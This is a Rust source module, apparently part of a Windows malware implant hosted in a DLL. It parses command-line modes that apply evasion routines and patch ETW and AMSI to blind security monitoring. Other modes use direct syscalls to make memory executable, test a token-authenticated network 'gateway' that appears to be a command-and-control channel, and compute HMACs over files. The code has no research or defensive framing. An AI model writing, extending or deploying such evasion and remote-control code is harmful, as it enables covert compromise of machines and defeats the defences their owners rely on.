//! Argument handling and offline modes. The DLL host passes its command tail.
use std::sync::atomic::Ordering;
use std::sync::mpsc::{channel, Receiver, Sender};

use crate::cmd;
use crate::json;
use crate::net;
use crate::os;

use super::check;
use super::util::{pid_of_name, DEBUG};
use super::{selftest, Flags};

pub fn cli() {
    cli_args(std::env::args().collect());
}

pub fn cli_args(args: Vec<String>) {
    let has = |f: &str| args.iter().any(|a| a == f);
    DEBUG.store(has("--debug"), Ordering::Relaxed);
    super::run::install_hook();
    if !has("--selftest") && !has("--sctest") {
        os::evasion::apply_all();
    }

    if has("--selftest") {
        std::process::exit(selftest::run());
    }
    if let Some(i) = args.iter().position(|a| a == "--ppid") {
        let me = std::process::id();
        let par = pid_of_name(None, Some(me)).unwrap_or(0);
        let line = format!("pid={me} parent={par}");
        println!("{line}");
        if let Some(out) = args.get(i + 1) {
            let _ = std::fs::write(out, &line);
        }
        std::process::exit(0);
    }
    if has("--check") {
        std::process::exit(check::run());
    }
    if has("--sctest") {
        println!("resolved={}", os::syscalls::direct());
        let mut buf = vec![0u8; 64];
        let addr = buf.as_mut_ptr();
        println!("old={:?}", unsafe { os::syscalls::protect(addr, 64, 0x04) });
        unsafe { std::ptr::write_volatile(addr, 0x90) };
        println!("restored={:?}", unsafe {
            os::syscalls::protect(addr, 64, 0x20)
        });
        println!(
            "etw={} amsi={}",
            os::evasion::patch_etw(),
            os::evasion::patch_amsi()
        );
        std::process::exit(0);
    }
    if has("--gwtest") {
        let (tx, rx): (Sender<json::Msg>, Receiver<json::Msg>) = channel();
        std::thread::spawn(move || {
            for m in rx {
                println!("msg {} {}", m.id, m.content);
            }
        });
        let mut sess = net::gateway::Session {
            seq: 0,
            sid: String::new(),
            own: String::new(),
        };
        let mut cursor = String::new();
        let own = std::sync::Arc::new(std::sync::Mutex::new(String::new()));
        let token = os::state::State::load()
            .get("token")
            .unwrap_or_else(os::config::token);
        match net::gateway::probe() {
            Ok(()) => println!("connect ok"),
            Err(e) => println!("connect fail: {e}"),
        }
        let end = net::gateway::run(&token, &mut sess, &tx, &|| false, &mut cursor, &own);
        let tag = match end {
            net::gateway::End::Quiesce => "quiesce",
            net::gateway::End::Retry => "retry",
            net::gateway::End::Fatal(c) => {
                println!("fatal close {c}");
                "fatal"
            }
        };
        println!("gateway returned {tag} cursor={cursor}");
        std::process::exit(0);
    }
    if let Some(i) = args.iter().position(|a| a == "--hmac") {
        // stdout is lost in a GUI-subsystem build: always write <file>.hmac
        let Some(path) = args.get(i + 1) else {
            std::process::exit(2);
        };
        let ver = args.get(i + 2).map(|s| s.as_str()).unwrap_or("");
        match std::fs::read(path) {
            Ok(b) => {
                let mac = if ver.is_empty() {
                    cmd::hmac_hex(&b)
                } else {
                    cmd::hmac_hex_ver(&b, ver)
                };
                println!("{mac}");
                let _ = std::fs::write(format!("{path}.hmac"), &mac);
                std::process::exit(0);
            }
            Err(_) => std::process::exit(2),
        }
    }

    super::run::start(Flags {
        now: has("--now"),
        debug: has("--debug"),
        wait: has("--wait"),
    });
}
